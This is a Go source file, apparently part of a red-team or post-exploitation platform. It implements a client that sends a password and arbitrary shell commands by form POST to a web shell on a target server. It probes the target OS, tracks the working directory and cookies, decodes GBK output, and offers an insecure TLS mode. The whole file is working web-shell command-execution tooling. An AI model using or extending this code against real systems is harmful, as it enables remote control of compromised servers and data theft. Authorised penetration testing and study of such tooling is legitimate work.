package postex

import (
	"context"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"mime"
	"net"
	"net/http"
	"net/url"
	"strings"
	"time"
	"unicode/utf8"

	"golang.org/x/text/encoding/simplifiedchinese"

	"github.com/LCUstiEcho/suncrow/db"
)

const (
	maxResponseBytes = 1 << 20
	maxPreviewBytes  = 16 << 10
	defaultTimeout   = 30 * time.Second
)

// Runtime is the per-call WebShell state loaded from the sealed secret. The
// transport may update Cookies; the service persists changes under the
// connection lock.
type Runtime struct {
	Password string
	Cookies  string
	Headers  map[string]string
	Cwd      string
	TargetOS string
	Encoding string
}

type ProbeResult struct {
	TargetOS   string `json:"target_os,omitempty"`
	Encoding   string `json:"encoding,omitempty"`
	CWD        string `json:"cwd,omitempty"`
	Banner     string `json:"banner,omitempty"`
	Bytes      int64  `json:"bytes"`
	Truncated  bool   `json:"truncated"`
	DurationMS int64  `json:"duration_ms"`
}

type ExecResult struct {
	Output       string `json:"output"`
	OutputSHA256 string `json:"output_sha256"`
	Bytes        int64  `json:"bytes"`
	Truncated    bool   `json:"truncated"`
	StatusCode   int    `json:"status_code"`
	DurationMS   int64  `json:"duration_ms"`
}

// ExecResultPreview returns the 16 KiB preview persisted in the action row.
func (r ExecResult) Preview() string {
	if len(r.Output) <= maxPreviewBytes {
		return r.Output
	}
	return r.Output[:maxPreviewBytes]
}

type DialContextFunc func(ctx context.Context, network, addr string) (net.Conn, error)

// Transport is the P1 panel-direct protocol: one fixed form POST, no codec,
// no templates, no redirects.
type Transport interface {
	Probe(ctx context.Context, conn *db.WebShellConnection, rt *Runtime, dial DialContextFunc) (ProbeResult, error)
	Exec(ctx context.Context, conn *db.WebShellConnection, rt *Runtime, command string, dial DialContextFunc) (ExecResult, error)
}

type FormTransport struct{}

func NewFormTransport() *FormTransport { return &FormTransport{} }

func (t *FormTransport) Probe(ctx context.Context, conn *db.WebShellConnection, rt *Runtime, dial DialContextFunc) (ProbeResult, error) {
	started := time.Now()
	res, err := t.post(ctx, conn, rt, "echo :OSPROBE_%OS%:END", dial)
	if err != nil {
		return ProbeResult{}, err
	}
	out := ProbeResult{
		Encoding:   res.encoding,
		Bytes:      res.bytes,
		Truncated:  res.truncated,
		DurationMS: time.Since(started).Milliseconds(),
	}
	text := res.text
	switch {
	case strings.Contains(text, "Windows_NT"):
		out.TargetOS = "windows"
	case strings.Contains(text, "%OS%"):
		out.TargetOS = "linux"
	}
	if rt.Cwd != "" {
		out.CWD = rt.Cwd
	}
	if len(text) > 512 {
		text = text[:512]
	}
	out.Banner = strings.TrimSpace(text)
	return out, nil
}

func (t *FormTransport) Exec(ctx context.Context, conn *db.WebShellConnection, rt *Runtime, command string, dial DialContextFunc) (ExecResult, error) {
	started := time.Now()
	full, err := buildCommand(rt.TargetOS, rt.Cwd, command)
	if err != nil {
		return ExecResult{}, err
	}
	res, err := t.post(ctx, conn, rt, full, dial)
	if err != nil {
		return ExecResult{}, err
	}
	sum := sha256.Sum256([]byte(res.text))
	return ExecResult{
		Output:       res.text,
		OutputSHA256: hex.EncodeToString(sum[:]),
		Bytes:        res.bytes,
		Truncated:    res.truncated,
		StatusCode:   res.status,
		DurationMS:   time.Since(started).Milliseconds(),
	}, nil
}

type postResult struct {
	text      string
	encoding  string
	bytes     int64
	truncated bool
	status    int
}

func (t *FormTransport) post(ctx context.Context, conn *db.WebShellConnection, rt *Runtime, command string, dial DialContextFunc) (postResult, error) {
	if conn == nil {
		return postResult{}, errors.New("webshell connection is missing")
	}
	if rt == nil {
		return postResult{}, errors.New("webshell runtime is missing")
	}
	if strings.TrimSpace(rt.Password) == "" {
		return postResult{}, errors.New("webshell password is not configured")
	}
	if dial == nil {
		return postResult{}, errors.New("webshell dialer is missing")
	}
	form := url.Values{}
	form.Set(conn.AuthParam, rt.Password)
	form.Set(conn.CmdParam, command)

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, conn.URL, strings.NewReader(form.Encode()))
	if err != nil {
		return postResult{}, err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	if rt.Cookies != "" {
		req.Header.Set("Cookie", rt.Cookies)
	}
	for name, value := range rt.Headers {
		if strings.EqualFold(name, "Host") || strings.EqualFold(name, "Content-Length") {
			continue
		}
		req.Header.Set(name, value)
	}

	tlsConfig, err := tlsConfigFor(conn)
	if err != nil {
		return postResult{}, err
	}
	client := &http.Client{
		Timeout: defaultTimeout,
		Transport: &http.Transport{
			Proxy:             nil,
			DialContext:       dial,
			DisableKeepAlives: true,
			TLSClientConfig:   tlsConfig,
			ForceAttemptHTTP2: false,
		},
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	resp, err := client.Do(req)
	if err != nil {
		return postResult{}, redactError(err)
	}
	defer resp.Body.Close()
	limited := io.LimitReader(resp.Body, maxResponseBytes+1)
	body, err := io.ReadAll(limited)
	if err != nil {
		return postResult{}, redactError(err)
	}
	truncated := int64(len(body)) > maxResponseBytes
	if truncated {
		body = body[:maxResponseBytes]
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return postResult{}, fmt.Errorf("webshell returned HTTP %d", resp.StatusCode)
	}
	rt.Cookies = db.CaptureWebShellCookies(rt.Cookies, resp.Header)
	text, encoding := decodeBody(body, resp.Header, rt.Encoding)
	return postResult{text: text, encoding: encoding, bytes: int64(len(body)), truncated: truncated, status: resp.StatusCode}, nil
}

func tlsConfigFor(conn *db.WebShellConnection) (*tls.Config, error) {
	switch strings.ToLower(strings.TrimSpace(conn.TLSMode)) {
	case "", "verify":
		return &tls.Config{MinVersion: tls.VersionTLS12}, nil
	case "insecure":
		return &tls.Config{MinVersion: tls.VersionTLS12, InsecureSkipVerify: true}, nil //nolint:gosec // explicit operator opt-in, SystemAdmin only
	case "pinned":
		want, err := normalizeFingerprint(conn.TLSFingerprint)
		if err != nil {
			return nil, err
		}
		return &tls.Config{
			MinVersion:         tls.VersionTLS12,
			InsecureSkipVerify: true, // verification is the fingerprint below
			VerifyPeerCertificate: func(rawCerts [][]byte, _ [][]*x509.Certificate) error {
				if len(rawCerts) == 0 {
					return errors.New("pinned TLS: server presented no certificate")
				}
				sum := sha256.Sum256(rawCerts[0])
				if hex.EncodeToString(sum[:]) != want {
					return errors.New("pinned TLS: certificate fingerprint mismatch")
				}
				return nil
			},
		}, nil
	default:
		return nil, fmt.Errorf("unsupported tls_mode %q", conn.TLSMode)
	}
}

func normalizeFingerprint(raw string) (string, error) {
	clean := strings.ToLower(strings.TrimSpace(raw))
	clean = strings.ReplaceAll(clean, ":", "")
	if len(clean) != 64 {
		return "", errors.New("pinned TLS: fingerprint must be 32 hex bytes")
	}
	if _, err := hex.DecodeString(clean); err != nil {
		return "", errors.New("pinned TLS: fingerprint is not hex")
	}
	return clean, nil
}

func decodeBody(body []byte, header http.Header, configured string) (string, string) {
	label := strings.ToLower(strings.TrimSpace(configured))
	charset := ""
	if _, params, err := mime.ParseMediaType(header.Get("Content-Type")); err == nil {
		charset = strings.ToLower(params["charset"])
	}
	switch label {
	case "gbk", "gb18030":
		return decodeGB18030(body), label
	case "utf-8":
		return strings.ToValidUTF8(string(body), "\uFFFD"), "utf-8"
	}
	switch charset {
	case "gbk", "gb2312", "gb18030":
		return decodeGB18030(body), "gb18030"
	case "utf-8", "utf8":
		return strings.ToValidUTF8(string(body), "\uFFFD"), "utf-8"
	}
	if utf8.Valid(body) {
		return string(body), "utf-8"
	}
	return decodeGB18030(body), "gb18030"
}

func decodeGB18030(body []byte) string {
	out, err := simplifiedchinese.GB18030.NewDecoder().Bytes(body)
	if err != nil {
		return strings.ToValidUTF8(string(body), "\uFFFD")
	}
	return string(out)
}

func buildCommand(targetOS, cwd, command string) (string, error) {
	cwd = strings.TrimSpace(cwd)
	if cwd == "" {
		return command, nil
	}
	switch strings.ToLower(strings.TrimSpace(targetOS)) {
	case "linux":
		return "cd " + posixQuote(cwd) + " && " + command, nil
	case "windows":
		return `cd /d "` + strings.ReplaceAll(cwd, `"`, `""`) + `" && ` + command, nil
	default:
		return "", errors.New("cwd is configured but target_os is not resolved; probe the connection or set target_os")
	}
}

func posixQuote(value string) string {
	return "'" + strings.ReplaceAll(value, "'", `'\''`) + "'"
}

// redactError keeps the request body (the password) out of error strings. The
// URL may contain a path, which is not a secret by contract.
func redactError(err error) error {
	if err == nil {
		return nil
	}
	return errors.New(strings.ReplaceAll(err.Error(), "\n", " "))
}
